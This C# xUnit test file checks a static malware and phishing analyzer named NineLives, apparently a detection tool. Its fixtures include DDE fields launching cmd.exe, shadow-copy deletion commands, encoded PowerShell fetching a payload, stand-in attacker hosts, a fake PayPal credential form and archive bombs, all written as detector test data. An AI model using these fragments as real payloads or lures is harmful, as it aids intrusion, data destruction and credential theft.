using System.Diagnostics;
using System.IO.Compression;
using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>What ordinary files score, and which delivery tricks are found.</summary>
public sealed class StaticArtifactAnalyzerTests
{
    private const string HyperlinkType = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink";
    private const string TemplateType = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate";

    public static TheoryData<string, byte[], string> OrdinaryFiles => new()
    {
        { "report.pdf", [.. "%PDF-1.7\n"u8, .. Noise(200_000), .. "\n/URI (https://www.example.org/report)\n/OpenAction [3 0 R /Fit]"u8], "PDF Document" },
        { "logo.png", [0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, .. Noise(100_000)], "Image" },
        { "photo.jpg", [0xFF, 0xD8, 0xFF, 0xE0, .. Noise(100_000)], "Image" },
        { "letter.docx", Office(("word/_rels/document.xml.rels", Relationship(HyperlinkType, "https://www.example.org/"))), "Office Open XML Document (OOXML)" },
        { "photos.zip", Zip(("a.jpg", Noise(5000)), ("notes/readme.txt", "hello"u8.ToArray())), "ZIP Archive" },
        { "page.html", "<!DOCTYPE html><html xmlns=\"http://www.w3.org/1999/xhtml\"><body>Hi</body></html>"u8.ToArray(), "HTML / Script Document" },
        { "Main.class", [0xCA, 0xFE, 0xBA, 0xBE, 0, 0, 0, 65, .. new byte[50]], "Java Class File" },
        { "notes.txt", "Meeting at ten in the main room."u8.ToArray(), "Plain Text" }
    };

    [Theory]
    [MemberData(nameof(OrdinaryFiles))]
    public void OrdinaryFile_IsBenign(string name, byte[] content, string type)
    {
        var result = Analyze(name, content);

        Assert.Equal(type, result.DetectedFileType);
        Assert.True(result.Verdict == ThreatVerdict.Benign, $"{result.RiskScore}: {string.Join(" | ", result.Findings)}");
        Assert.DoesNotContain(result.CarvedIocs, i => i.Value.Contains("w3.org") || i.Value.Contains("openxmlformats"));
    }

    public static TheoryData<string, byte[], string> Tricks => new()
    {
        { "invoice.docm", Office(("word/vbaProject.bin", Noise(2000))), "NL-YARA-014" },
        { "budget.xlsm", Office(("xl/macrosheets/sheet1.xml", "x"u8.ToArray())), "NL-YARA-014" },
        { "old.doc", [0xD0, 0xCF, 0x11, 0xE0, .. new byte[60], .. Encoding.Unicode.GetBytes("_VBA_PROJECT_CUR")], "NL-YARA-014" },
        { "quote.docx", Office(("word/_rels/settings.xml.rels", Relationship(TemplateType, "https://template-host.sbs/a.dotm"))), "NL-YARA-016" },
        { "thesis.doc", [0xD0, 0xCF, 0x11, 0xE0, .. Noise(500), .. "\0Equation.3\0"u8], "NL-YARA-015" },
        { "scan.zip", Zip(("scan_0412.pdf.js", "x"u8.ToArray())), "NL-YARA-017" },
        { "docs.zip", Zip(("folder/Contract.LNK", "x"u8.ToArray())), "NL-YARA-017" },
        { "setup.zip", Zip(("setup.exe", Noise(3000))), "NL-YARA-018" },
        { "secret.zip", Encrypted(Zip(("statement.pdf", Noise(3000)))), "NL-YARA-019" },
        { "dde.docx", Office(("word/a.xml", Word("<w:r><w:instrText> dde</w:instrText></w:r><w:r><w:instrText>auto cmd.exe \"/k calc\"</w:instrText></w:r>"))), "NL-YARA-020" },
        { "nested.docx", Office(("word/a.xml", Word("<w:r><w:instrText>IF 1 = </w:instrText><w:fldChar w:fldCharType='begin'/><w:instrText>DDE excel x</w:instrText></w:r>"))), "NL-YARA-020" },
        { "dde.xlsx", Office(("xl/externalLinks/externalLink1.xml", "<externalLink><ddeLink ddeService=\"cmd\" ddeTopic=\"/c calc\"/></externalLink>"u8.ToArray())), "NL-YARA-020" },
        { "form.pdf", [.. "%PDF-1.7\n1 0 obj << /S /JavaScript /JS (app.alert(1)) >>"u8], "NL-YARA-013" }
    };

    [Theory]
    [MemberData(nameof(Tricks))]
    public void DeliveryTrick_IsFoundAndMappedToAttack(string name, byte[] content, string rule)
    {
        var result = Analyze(name, content);

        Assert.True(result.MatchedRules.Any(r => r.RuleId == rule), string.Join(" | ", result.Findings));
        Assert.NotEmpty(AttackTechniqueMapper.Map([], [result]));
    }

    [Theory]
    [InlineData(0)]
    [InlineData(1)]
    public void Utf16Strings_AreFoundAtAnyOffset(int offset)
    {
        byte[] program = [(byte)'M', (byte)'Z', .. new byte[100 + offset], .. Encoding.Unicode.GetBytes("vssadmin delete shadows /all"), 1, 1];

        Assert.Contains(Analyze("tool.exe", program).MatchedRules, r => r.RuleId == "NL-YARA-006");
    }

    [Theory]
    [InlineData("a.js", "s.Run('x'); el.id = foo.name; $x.click(); fetch('https://evil.sbs/a'); var h = \"cdn.evil.top\"; go(`c2.evil.xyz`)", "cdn.evil.top c2.evil.xyz evil.sbs")]
    [InlineData("a.ps1", "$c = New-Object System.Net.WebClient; $c.name; iwr drop.evil.sbs/p.exe; [Net.Sockets]; tcp evil.top:4444", "drop.evil.sbs evil.top")]
    [InlineData("a.html", "<html><p>evil.sbs</p><script>document.body.id; window.location.link</script></html>", "evil.sbs")]
    [InlineData("hosts.txt", "blocked: evil.sbs and s.run", "evil.sbs s.run")]
    public void NamesInProgramCode_AreNotMistakenForDomains(string file, string text, string expected)
    {
        var domains = Analyze(file, Encoding.UTF8.GetBytes(text)).CarvedIocs.Where(i => i.Type == IocType.Domain).Select(i => i.Value);

        Assert.Equal(expected.Split(' ').Order(), domains.Order());
    }

    [Fact]
    public void PaddingDoesNotHideAPayload_AndLargeFilesStayFast()
    {
        var ascii = Encoding.ASCII.GetBytes(string.Concat(Enumerable.Repeat("harmless text \n", 400_000)));
        byte[] script = [.. ascii[..2_000_000], .. "\nvssadmin delete shadows /all"u8];
        Assert.Contains(Analyze("padded.bat", script).MatchedRules, r => r.RuleId == "NL-YARA-006");

        var elapsed = Stopwatch.StartNew();
        Analyze("largest.bin", [.. Enumerable.Repeat(ascii, 5).SelectMany(a => a).Take(25_000_000)]);
        Assert.InRange(elapsed.Elapsed.TotalSeconds, 0, 5);

        byte[] program =
        [
            (byte)'M', (byte)'Z', .. Encoding.Unicode.GetBytes("AmsiScanBuffer"), 1, 1, .. ascii, 0,
            .. "powershell -EncodedCommand AAAA https://late-payload.sbs/x"u8
        ];

        var result = Analyze("large.exe", program);

        Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-YARA-011");
        Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-YARA-001");
        Assert.Contains(result.CarvedIocs, i => i.Value == "https://late-payload.sbs/x");
    }

    [Fact]
    public void LinksInsideOfficeDocuments_BecomeIndicators()
    {
        var result = Analyze("lure.docx", Office(("word/_rels/document.xml.rels", Relationship(HyperlinkType, "https://sign-in.cfd/m365"))));

        Assert.Contains(result.CarvedIocs, i => i.Type == IocType.Url && i.Value == "https://sign-in.cfd/m365");
    }

    public static TheoryData<string, byte[]> LinksInDocumentBodies => new()
    {
        { "word/document2.xml", Word("<w:r><w:fldChar w:fldCharType='begin'/></w:r><w:r><w:instrText>HYPER</w:instrText></w:r><w:r><w:instrText>LINK \"https://sign-in.cfd/m365?a=1&amp;b=2\"</w:instrText></w:r><w:r><w:fldChar w:fldCharType='end'/></w:r>") },
        { "word/header1.xml", Word("<w:fldSimple w:instr=' HYPERLINK &quot;https://sign-in.cfd/m365?a=1&amp;b=2&quot; '/>") },
        { "word/footnotes.xml", Word("<w:r><w:t>Copy https://sign-in.</w:t></w:r><w:r><w:t>cfd/m365?a=1&amp;b=2 to your browser</w:t></w:r>") },
        { "xl/worksheets/sheet1.xml", "<worksheet><c><f>HYPERLINK(&quot;https://sign-in.cfd/m365?a=1&amp;b=2&quot;,&quot;Open&quot;)</f><v>Open</v></c></worksheet>"u8.ToArray() },
        { "xl/connections.xml", "<connections><connection><webPr url='https://sign-in.cfd/m365?a=1&amp;b=2'/></connection></connections>"u8.ToArray() }
    };

    [Theory]
    [MemberData(nameof(LinksInDocumentBodies))]
    public void LinksInTheBodyOfOfficeDocuments_BecomeIndicators(string part, byte[] content)
    {
        var result = Analyze("lure.docx", Office((part, content)));

        Assert.Contains(result.CarvedIocs, i => i.Type == IocType.Url && i.Value == "https://sign-in.cfd/m365?a=1&b=2");
        Assert.DoesNotContain(result.CarvedIocs, i => i.Value.Contains("openxmlformats", StringComparison.Ordinal));
        Assert.DoesNotContain(result.Findings, f => f.Contains("may have been missed"));
    }

    [Fact]
    public void OpenDocumentLinks_BecomeIndicators()
    {
        var body = "<office xmlns:xlink=\"http://www.w3.org/1999/xlink\"><a xlink:href=\"https://sign-in.cfd/odf\">Open</a></office>"u8.ToArray();

        Assert.Contains(Analyze("a.odt", Zip(("content.xml", body))).CarvedIocs, i => i.Value == "https://sign-in.cfd/odf");
    }

    [Fact]
    public void DocumentThatIsTooLong_SaysSoAndKeepsWhatWasFound()
    {
        var link = Word("<w:r><w:t>https://sign-in.cfd/first</w:t></w:r>");
        var padding = Encoding.ASCII.GetBytes($"<w>{new string(' ', 20_000_000)}</w>");

        var result = Analyze("a.docx", Office(("word/a.xml", link), ("word/b.xml", padding)));

        Assert.Contains(result.CarvedIocs, i => i.Value == "https://sign-in.cfd/first");
        Assert.Contains(result.Findings, f => f.Contains("may have been missed"));
    }

    [Fact]
    public void FilesInArchives_AreAnalysedLikeAttachments()
    {
        var page = "<html><title>PayPal login</title><form action='https://collect.sign-in.cfd/p'><input type=password></form></html>"u8.ToArray();
        var zip = Zip(("logo.png", [0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, .. Noise(500)]), ("docs/Invoice.html", page));

        foreach (var (name, content) in new (string, byte[])[]
                 {
                     ("a.zip", zip), ("a.zip", Zip(("inner.zip", zip))), ("a.html.gz", Gzip(page)), ("a.tgz", Gzip(Tar("Invoice.html", page))),
                     ("a.docx", Office(("word/embeddings/Invoice.html", page))), ("a.docx", Office(("word/Invoice.html", page)))
                 })
        {
            var result = Analyze(name, content);
            var file = result.WithAttachments().Single(r => r.FileName is "Invoice.html" or "a.html");

            Assert.Equal((ThreatVerdict.Malicious, ThreatVerdict.Malicious), (file.Verdict, result.Verdict));
            Assert.Equal(Convert.ToHexStringLower(System.Security.Cryptography.SHA256.HashData(page)), file.Sha256);
            Assert.NotNull(file.ContainedIn);
            Assert.DoesNotContain(AttackTechniqueMapper.Map([], [.. result.WithAttachments()]), t => t.Id == "T1566.001");
            Assert.Contains(result.CarvedIocs, i => i.Value == "https://collect.sign-in.cfd/p");
        }
    }

    [Fact]
    public void LargeArchive_ListsTheRiskiestFilesFirst_AndSaysWhatWasLeftOut()
    {
        var files = Enumerable.Range(0, 130).Select(i => ($"notes{i}.txt", "Meeting at ten."u8.ToArray())).ToArray();
        files[60] = ("run.ps1", "vssadmin delete shadows /all /quiet"u8.ToArray());

        var result = Analyze("a.zip", Zip(files));

        Assert.Equal(("run.ps1", 10), (result.Attachments![0].FileName, result.Attachments.Count));
        Assert.Contains(result.Findings, f => f.StartsWith("30 files in a.zip were not analysed") && f.Contains("may have been missed"));
    }

    [Fact]
    public void HostileArchives_AreHandledQuickly()
    {
        // 200 MB of zeros in a relationship file, a file that ends early, and an XML entity bomb
        var bomb = Office(("word/_rels/a.rels", new byte[200_000_000]));
        var truncated = Zip(("a.txt", Noise(5000)))[..3000];
        var documentBomb = Office(("word/a.xml", new byte[200_000_000]), ("word/b.xml", Encoding.ASCII.GetBytes(string.Concat(Enumerable.Repeat("<a b='://'>", 1_000_000)))));
        var fileBombs = Zip(Enumerable.Range(0, 200).Select(i => ($"{i}.txt", new byte[1_000_000])).ToArray());
        var nested = fileBombs;
        for (var i = 0; i < 5; i++)
        {
            nested = Zip(("a.zip", nested), ("b.zip", nested), ("c.zip", nested));
        }

        var entities = Office(("word/_rels/b.rels", "<!DOCTYPE r [<!ENTITY a \"aaaa\"><!ENTITY b \"&a;&a;&a;\">]><Relationships>&b;</Relationships>"u8.ToArray()));
        var elapsed = Stopwatch.StartNew();

        foreach (var content in new[] { bomb, documentBomb, truncated, entities, fileBombs, nested, Gzip(new byte[200_000_000]) })
        {
            Assert.NotEqual(ThreatVerdict.Malicious, Analyze("a.docx", content).Verdict);
        }

        Assert.InRange(elapsed.Elapsed.TotalSeconds, 0, 5);
    }

    private static StaticArtifactAnalysisResult Analyze(string name, byte[] content) => new StaticArtifactAnalyzer(new IocExtractor()).Analyze(name, content);

    private static byte[] Noise(int length)
    {
        var bytes = new byte[length];
        new Random(7).NextBytes(bytes);
        return bytes;
    }

    private static byte[] Relationship(string type, string target) => Encoding.UTF8.GetBytes(
        $"""<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="{type}" Target="{target}" TargetMode="External"/></Relationships>""");

    private static byte[] Word(string content) => Encoding.UTF8.GetBytes(
        $"<w:document xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\"><w:body><w:p>{content}</w:p></w:body></w:document>");

    private static byte[] Gzip(byte[] content)
    {
        using var output = new MemoryStream();
        using (var gzip = new GZipStream(output, CompressionLevel.Fastest))
        {
            gzip.Write(content);
        }

        return output.ToArray();
    }

    private static byte[] Tar(string name, byte[] content)
    {
        using var output = new MemoryStream();
        using (var tar = new System.Formats.Tar.TarWriter(output, leaveOpen: true))
        {
            tar.WriteEntry(new System.Formats.Tar.PaxTarEntry(System.Formats.Tar.TarEntryType.RegularFile, name) { DataStream = new MemoryStream(content) });
        }

        return output.ToArray();
    }

    private static byte[] Office(params (string Name, byte[] Content)[] parts) =>
        Zip([("[Content_Types].xml", "<Types/>"u8.ToArray()), ("word/document.xml", "<w/>"u8.ToArray()), .. parts]);

    private static byte[] Zip(params (string Name, byte[] Content)[] entries)
    {
        using var buffer = new MemoryStream();
        using (var archive = new ZipArchive(buffer, ZipArchiveMode.Create, leaveOpen: true))
        {
            foreach (var (name, content) in entries)
            {
                using var stream = archive.CreateEntry(name, CompressionLevel.Fastest).Open();
                stream.Write(content);
            }
        }

        return buffer.ToArray();
    }

    /// <summary>Sets the encryption bit in the central directory, which is what an analyser can see without the password.</summary>
    private static byte[] Encrypted(byte[] zip)
    {
        var index = zip.AsSpan().IndexOf("PK\u0001\u0002"u8);
        zip[index + 8] |= 1;
        return zip;
    }
}
